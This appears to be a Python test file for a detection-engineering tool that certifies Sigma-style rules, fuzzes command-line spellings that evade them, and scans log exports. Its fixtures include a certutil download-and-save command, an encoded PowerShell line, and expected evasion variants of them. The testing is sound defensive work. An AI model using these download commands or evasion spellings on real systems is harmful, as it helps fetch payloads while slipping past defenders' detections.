"""Each technique answers its question by itself, all of them run once together, and a rule from outside
the library is told which spellings slip past it."""
import json
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT / "tools"))
sys.path.insert(0, str(ROOT))

import certify  # noqa: E402
import scan  # noqa: E402
import techniques  # noqa: E402

SAMPLE = ROOT / "samples" / "replay"
WEAK = """title: Encoded PowerShell
logsource: {product: windows, category: process_creation}
detection:
  selection:
    Image|endswith: '\\powershell.exe'
    CommandLine|contains: 'powershell.exe -enc '
  condition: selection
"""
PLAIN = """title: Certutil cache
logsource: {product: windows, category: process_creation}
detection:
  selection:
    Image|endswith: '\\certutil.exe'
    CommandLine|contains: 'urlcache'
  condition: selection
"""
LOGON = """title: Failed logon
logsource: {product: windows, service: security}
detection:
  selection: {EventID: 4625}
  condition: selection
"""
CERTUTIL = {"Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil.exe -urlcache -split -f http://x/a.exe a.exe"}



def tool(name: str, *args: str, cwd: Path | None = None) -> subprocess.CompletedProcess:
    return subprocess.run([sys.executable, str(ROOT / "tools" / f"{name}.py"), *args], capture_output=True, text=True,
                          encoding="utf-8", cwd=cwd, env={"PYTHONUTF8": "1", "NO_BANNER": "1", "PATH": ""})


class TheTable(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.doc = techniques.load()

    def test_it_is_sound_and_its_page_is_current(self):
        self.assertEqual(techniques.problems(self.doc), [])
        self.assertEqual(techniques.PAGE.read_text(encoding="utf-8"), techniques.page(self.doc))

    def test_there_are_eight_and_each_leads_to_another_until_the_first_returns(self):
        known = techniques.by_id(self.doc)
        self.assertEqual(len(known), 8)
        at, walked = "certify", []
        for _ in known:
            walked.append(at)
            at = known[at]["then"]
        self.assertEqual(at, "certify")
        self.assertEqual(sorted(walked), sorted(known))

    def test_a_command_that_does_not_exist_is_reported(self):
        doc = json.loads(json.dumps(self.doc))
        doc["techniques"][0]["run"] = "rasd nosuch RULE.yml"
        self.assertIn("`rasd nosuch RULE.yml` is not a rasd command", techniques.problems(doc))

    def test_a_chain_that_skips_a_technique_is_reported(self):
        doc = json.loads(json.dumps(self.doc))
        doc["techniques"][0]["then"] = "certify"
        self.assertTrue(any("does not pass through every technique" in p for p in techniques.problems(doc)))

    def test_every_technique_can_be_tried_on_the_files_the_clone_ships_with(self):
        for t in self.doc["techniques"]:
            command, *args = t["try"].split()[1:]
            out = tool(command, *args, cwd=ROOT)
            self.assertEqual(out.returncode, 0, f"{t['try']}\n{out.stdout[-400:]}{out.stderr[-400:]}")
            self.assertTrue(out.stdout.strip(), t["try"])

    def test_a_try_that_names_a_missing_file_is_reported(self):
        doc = json.loads(json.dumps(self.doc))
        doc["techniques"][0]["try"] = "rasd certify detect/detections/nosuch/rule.yml"
        self.assertTrue(any("is not in the repository" in p for p in techniques.problems(doc)))

    def test_one_technique_is_described_with_what_follows_it(self):
        out = tool("techniques", "silence")
        self.assertEqual(out.returncode, 0, out.stderr)
        for word in ("run      rasd silence EXPORT", "try      rasd silence samples/", "takes", "gives", "alone", "then     rasd infer EXPORT"):
            self.assertIn(word, out.stdout)
        self.assertEqual(tool("techniques", "nosuch").returncode, 2)


class TheStepAfter(unittest.TestCase):
    """The closing line is read from the result, not fixed per technique."""

    def test_silence_points_to_the_routes_only_when_something_is_unattested(self):
        self.assertIn("3 detection-host pair(s) are quiet without proof", techniques.after("silence", {"counts": {"unattested": 3}}, "x.jsonl"))
        self.assertNotIn("without proof", techniques.after("silence", {"counts": {"unattested": 0}}, "x.jsonl"))

    def test_infer_tells_an_export_with_no_alert_from_one_fully_seen(self):
        self.assertIn("no alert in this export", techniques.after("infer", {"counts": {"alerts": 0}}, "x.jsonl"))
        self.assertIn("every implied step was seen", techniques.after("infer", {"counts": {"alerts": 2, "unseen": 0}}, "x.jsonl"))
        self.assertIn("2 implied step(s) raised no alert", techniques.after("infer", {"counts": {"alerts": 2, "unseen": 2}}, "x.jsonl"))

    def test_adopt_names_what_waits(self):
        self.assertIn("1 detection(s) wait on a field", techniques.after("adopt", {"counts": {"fix first": 1, "hold": 4}}, "x.jsonl"))
        self.assertIn("4 detection(s) are held", techniques.after("adopt", {"counts": {"fix first": 0, "hold": 4}}, "x.jsonl"))

    def test_every_export_reading_technique_ends_with_it(self):
        log = str(SAMPLE / "lab-day.jsonl")
        for name, args in (("doctor", [log]), ("adopt", ["--sample"]), ("silence", [log])):
            out = tool(name, *args)
            self.assertEqual(out.returncode, 0, out.stderr)
            self.assertTrue(out.stdout.strip().splitlines()[-1].startswith("next: "), name)


class ARuleFromOutside(unittest.TestCase):
    def certify_file(self, text: str) -> tuple[dict, str]:
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "rule.yml"
            path.write_text(text, encoding="utf-8")
            told = certify.outside(str(path))
            out = tool("certify", "rule.yml", cwd=Path(tmp))
        self.assertEqual(out.returncode, 0, out.stderr)
        return told, out.stdout

    def test_a_rule_tied_to_one_spelling_is_shown_each_spelling_that_slips(self):
        told, printed = self.certify_file(WEAK)
        self.assertEqual(told["state"], "evaded")
        slips = {e["variant"] for e in told["evasions"]}
        self.assertLessEqual({"exe_no_extension", "exe_quoted", "cmd_double_space", "ps_slash_prefix"}, slips)
        self.assertIn(f"{len(slips)} slip past", printed)
        self.assertIn("powershell -enc", printed)
        self.assertIn(f"next: {len(slips)} spelling(s) slip past", printed)

    def test_a_rule_that_holds_is_told_how_many_were_tried_and_what_that_does_not_prove(self):
        told, printed = self.certify_file(PLAIN)
        self.assertEqual(told["state"], "held")
        self.assertGreater(told["tried"], 0)
        self.assertIn(f"{told['tried']} tried on that event", printed)
        self.assertIn("none slips past", printed)
        self.assertEqual({e["category"] for e in told["plausible"]}, {"plausible"})

    def test_a_rule_that_is_not_a_process_creation_is_said_not_to_be_tried(self):
        told, printed = self.certify_file(LOGON)
        self.assertEqual(told["state"], "not judged")
        self.assertIn("spellings not tried", printed)

    def test_a_folder_is_read_for_every_file_that_holds_a_detection(self):
        with tempfile.TemporaryDirectory() as tmp:
            deep = Path(tmp) / "a" / "b"
            deep.mkdir(parents=True)
            (deep / "one.yml").write_text(WEAK, encoding="utf-8")
            (Path(tmp) / "two.yaml").write_text(LOGON, encoding="utf-8")
            (Path(tmp) / "config.yml").write_text("name: not a rule\n", encoding="utf-8")
            (Path(tmp) / "broken.yml").write_text("a: [1, 2\n", encoding="utf-8")
            found = certify.rule_files([tmp])
            self.assertEqual([Path(f).name for f in found], ["one.yml", "two.yaml"])
            empty = Path(tmp) / "empty"
            empty.mkdir()
            self.assertNotEqual(tool("certify", str(empty)).returncode, 0)

    def test_the_library_s_own_run_prints_no_outside_answer(self):
        out = tool("certify", "--filter", "T1046")
        self.assertEqual(out.returncode, 0, out.stderr)
        self.assertNotIn("spellings", out.stdout)


class WiderSpellings(unittest.TestCase):
    """Spellings that hold for most command-line programs are offered as plausible and kept out of the gate."""

    def names(self, event: dict, wider: bool) -> dict:
        import fuzz
        return {name: (cat, new) for name, cat, new in fuzz.variants(event, wider)}

    def test_the_gate_s_own_set_is_unchanged_by_them(self):
        self.assertFalse(set(self.names(CERTUTIL, False)) & {"arg_empty_quotes", "arg_quoted_half", "arg_tab_separator"})

    def test_quotes_inside_an_argument_a_slash_for_a_dash_and_a_tab_are_added_as_plausible(self):
        got = self.names(CERTUTIL, True)
        self.assertEqual(got["arg_empty_quotes"][1]["CommandLine"], 'certutil.exe -url""cache -sp""lit -f http://""x/a.exe a.""exe')
        self.assertEqual(got["arg_quoted_whole"][1]["CommandLine"], 'certutil.exe "-urlcache" "-split" "-f" http://x/a.exe a.exe')
        self.assertEqual(got["switch_dash_to_slash"][1]["CommandLine"], "certutil.exe /urlcache /split /f http://x/a.exe a.exe")
        self.assertIn("\t", got["arg_tab_separator"][1]["CommandLine"])
        for name in ("arg_empty_quotes", "arg_quoted_half", "arg_quoted_whole", "switch_dash_to_slash", "arg_tab_separator"):
            self.assertEqual(got[name][0], "plausible", name)

    def test_an_argument_already_quoted_is_left_as_it_is(self):
        event = {**CERTUTIL, "CommandLine": 'certutil.exe -f "C:\\Program Files\\a b.exe"'}
        self.assertIn('"C:\\Program Files\\a b.exe"', self.names(event, True)["arg_quoted_whole"][1]["CommandLine"])

    def test_a_process_that_is_not_windows_gets_none_of_them(self):
        event = {"Image": "/usr/bin/bash", "CommandLine": "bash -c whoami --all"}
        self.assertEqual(set(self.names(event, True)), set(self.names(event, False)))

    def test_powershell_keeps_its_own_spellings(self):
        event = {"Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "CommandLine": "powershell.exe -enc AAAA"}
        self.assertFalse(set(self.names(event, True)) - set(self.names(event, False)))

    def test_a_plausible_spelling_cannot_be_made_a_gate(self):
        self.assertEqual(tool("fuzz", "--wider", "--check").returncode, 2)
        self.assertEqual(tool("fuzz", "--wider", "--update-baseline").returncode, 2)

    def test_an_outside_rule_is_told_which_may_slip_and_to_try_them(self):
        with tempfile.TemporaryDirectory() as tmp:
            (Path(tmp) / "rule.yml").write_text(PLAIN, encoding="utf-8")
            out = tool("certify", "rule.yml", cwd=Path(tmp))
        self.assertIn("may slip", out.stdout)
        self.assertIn("run each once against the program the rule names", out.stdout)


class TheScan(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.tmp = tempfile.TemporaryDirectory()
        cls.report, cls.data = Path(cls.tmp.name) / "scan.md", Path(cls.tmp.name) / "scan.json"
        cls.out = tool("scan", "--sample", "--skip", "blindpath,infer", "--quiet", "--out", str(cls.report), "--json", str(cls.data))
        cls.doc = json.loads(cls.data.read_text(encoding="utf-8")) if cls.data.is_file() else {}

    @classmethod
    def tearDownClass(cls):
        cls.tmp.cleanup()

    def test_it_runs_the_parts_asked_for_and_each_carries_its_result_and_its_step(self):
        self.assertEqual(self.out.returncode, 0, self.out.stderr + self.out.stdout)
        self.assertEqual([p["part"] for p in self.doc["parts"]], ["doctor", "adopt", "silence"])
        for part in self.doc["parts"]:
            self.assertNotIn("failed", part)
            self.assertTrue(part["headline"])
            self.assertTrue(part["next"].startswith("next: "), part["part"])

    def test_each_part_says_what_the_technique_says_by_itself(self):
        log = str(SAMPLE / "lab-day.jsonl")
        alone = tool("doctor", log).stdout
        doctor = next(p for p in self.doc["parts"] if p["part"] == "doctor")
        self.assertIn(doctor["headline"], alone)
        self.assertEqual(doctor["next"], alone.strip().splitlines()[-1])

    def test_it_says_what_one_export_cannot_show(self):
        self.assertTrue(any(line.startswith("health:") for line in self.doc["not_read"]))
        self.assertIn("## Not read", self.report.read_text(encoding="utf-8"))

    def test_a_baseline_adds_health(self):
        health = ROOT / "samples" / "health"
        out = tool("scan", str(health / "today.jsonl"), "--baseline", str(health / "baseline.json"), "--only", "health", "--quiet")
        self.assertEqual(out.returncode, 0, out.stderr + out.stdout)
        self.assertIn("health", out.stdout)
        self.assertNotIn("health: one export cannot show", out.stdout)

    def test_your_own_rules_are_certified_beside_the_export_and_the_limit_is_said(self):
        with tempfile.TemporaryDirectory() as tmp:
            folder, data = Path(tmp) / "rules" / "windows", Path(tmp) / "scan.json"
            folder.mkdir(parents=True)
            for name, text in (("weak.yml", WEAK), ("plain.yaml", PLAIN), ("logon.yml", LOGON)):
                (folder / name).write_text(text, encoding="utf-8")
            (folder / "notes.yml").write_text("just: notes\n", encoding="utf-8")
            out = tool("scan", "--sample", "--rules", str(Path(tmp) / "rules"), "--only", "certify", "--quiet", "--json", str(data))
            doc = json.loads(data.read_text(encoding="utf-8"))
        self.assertEqual(out.returncode, 0, out.stdout + out.stderr)
        part = doc["parts"][0]
        self.assertEqual(part["part"], "certify")
        self.assertEqual(len(part["result"]["rules"]), 3)
        self.assertIn("3 rules · 1 with a spelling that slips past · 1 with one that may · 0 held · 1 not tried", part["headline"])
        self.assertTrue(any("weak.yml" in line for line in part["findings"]))
        self.assertTrue(any("through the library's rules, not yours" in line for line in doc["not_read"]))

    def test_without_rules_the_scan_says_none_was_given(self):
        self.assertTrue(any(line.startswith("certify: no rule of your own") for line in self.doc["not_read"]))
        self.assertEqual(tool("scan", "--sample", "--rules", "no-such-folder").returncode, 2)

    def test_a_missing_file_and_an_unknown_part_are_refused(self):
        self.assertEqual(tool("scan", "no-such-export.jsonl").returncode, 2)
        self.assertEqual(tool("scan", "--sample", "--only", "nosuch").returncode, 2)

    def test_an_empty_export_is_refused(self):
        with tempfile.TemporaryDirectory() as tmp:
            empty = Path(tmp) / "empty.jsonl"
            empty.write_text("\n", encoding="utf-8")
            out = tool("scan", str(empty), "--quiet")
        self.assertEqual(out.returncode, 2)
        self.assertIn("holds no record", out.stderr)

    def test_a_part_that_cannot_finish_is_named_and_the_others_still_answer(self):
        with tempfile.TemporaryDirectory() as tmp:
            undated = Path(tmp) / "undated.jsonl"
            undated.write_text('{"EventID": 1, "Image": "C:\\\\Windows\\\\System32\\\\cmd.exe"}\n', encoding="utf-8")
            out = tool("scan", str(undated), "--only", "doctor,silence", "--quiet")
        self.assertEqual(out.returncode, 1, out.stdout + out.stderr)
        self.assertIn("did not finish", out.stdout)
        self.assertIn("ready", out.stdout)

    def test_the_headline_counts_what_the_result_holds(self):
        rows = {"rows": [{"verdict": "READY"}, {"verdict": "BLIND"}, {"verdict": "BLIND"}]}
        self.assertEqual(scan.headline("doctor", rows), "1 ready · 0 degraded · 0 quiet · 2 blind")


if __name__ == "__main__":
    unittest.main()
